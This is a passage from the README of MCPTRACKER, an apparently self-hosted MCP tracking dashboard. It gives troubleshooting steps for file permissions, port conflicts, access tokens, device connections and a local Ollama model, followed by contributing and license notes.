Find the full path with `which claude` (as yourself, not with sudo). Setting `CLAUDE_CLI_PATH` alone isn't enough for the `mcptracker` user: it also needs to be able to read your sign-in.

### "permission denied" on `mcptracker.token`

If you once ran MCPTRACKER with `sudo`, it created `mcptracker.token`, `mcptracker.sqlite` (and maybe `mcptracker-tls.*`) owned by root. Running it as yourself then fails with `open mcptracker.token: permission denied`. Give the files back to yourself:

```bash
sudo chown "$USER":"$USER" mcptracker.token mcptracker.sqlite* mcptracker-tls.* 2>/dev/null
```

(Or `sudo chown -R "$USER":"$USER" .` inside the MCPtracker folder.) Then run it again without sudo.

### "address already in use"

Something already listens on port 3000, usually the systemd service you installed earlier. Stop it before running by hand:

```bash
sudo systemctl stop mcptracker          # or: sudo systemctl disable --now mcptracker
sudo ss -ltnp | grep :3000              # see what holds the port
```

On Windows: `netstat -ano | findstr :3000` and end that process, or close the other MCPTRACKER window. You can also run on another port with `PORT=3001` in `.env`.

### 401 Unauthorized in the dashboard or in Claude

The generated token belongs to the folder it was created in (next to the database). Running MCPTRACKER from a different folder, or switching between a manual run and the service, creates a different token, so the one saved in your browser and in Claude's MCP config stops working.

1. Read the token the running server uses (see [Your access token](#3-your-access-token)).
2. Dashboard: click **Token** in the sidebar and paste the new one.
3. Claude Code: `claude mcp remove --scope user mcptracker`, then add it again with the new token.
4. Claude Desktop: update `MCPTRACKER_TOKEN` in `claude_desktop_config.json` and restart it.

To stop this happening, set a fixed `MCPTRACKER_TOKEN` in `.env`, or always run from the same folder.

### The dashboard no longer opens from another device after an update

Before v4.7 it was open to the network unless you closed it. Now set it once: see [Open it to your network](#open-it-to-your-network).

### "MCPTRACKER_TOKEN is too short to be safe"

From v4.7 on a token needs at least 16 characters. Put a longer one in `.env` (`openssl rand -hex 24` makes one), or remove the line and one is generated. Then paste the new one in the dashboard and in Claude's MCP settings.

### "MCPTracker does not answer to the name ..."

You opened it by a name it doesn't know. Use the IP address, or add the name to `TLS_HOSTNAMES` in `.env` and restart.

### Two devices won't connect (401, 400, Offline, connection refused)

Create the token on the device you are sending **to**, use that device's IP address instead of `localhost`, and match its `http` or `https`. Every error message is explained in [docs/CONNECT-DEVICES.md](docs/CONNECT-DEVICES.md#fix-a-problem).

### The version label shows "…"

The label next to the MCPTRACKER name fills in from the server (`/api/health`) as the page loads. If it stays at "…", the page can't reach the server: check that MCPTRACKER is still running and that the address is right. (Before v4.4 this label showed a fixed "v4.2" until the dashboard connected, which looked like an old version.)

---

### Local model: "Ollama is not running" or "model ... not downloaded"

Run `ollama list`. If the command is missing, install Ollama (section 7). If `qwen3.5:9b` is not listed, run `ollama pull qwen3.5:9b`. If Ollama runs on another machine or port, set `LOCAL_URL`. If `ollama ps` shows `100% CPU`, the NVIDIA driver is not in use: check `nvidia-smi`, then restart Ollama. If a task times out, raise `CLAUDE_TIMEOUT_MINUTES` or use `LOCAL_MODEL=qwen3.5:4b`.

## Contributing

Bug reports, ideas and pull requests are welcome. Start with [CONTRIBUTING.md](CONTRIBUTING.md), and please follow the [Code of Conduct](CODE_OF_CONDUCT.md). Report security problems privately as described in [SECURITY.md](SECURITY.md). For accessibility, see [ACCESSIBILITY.md](ACCESSIBILITY.md).

---

## License

Developed by **Mahamudul Shiraj** for the **NDSS SafeOSE '27 Hackathon (Track 01 — Universal Agent Client)**.
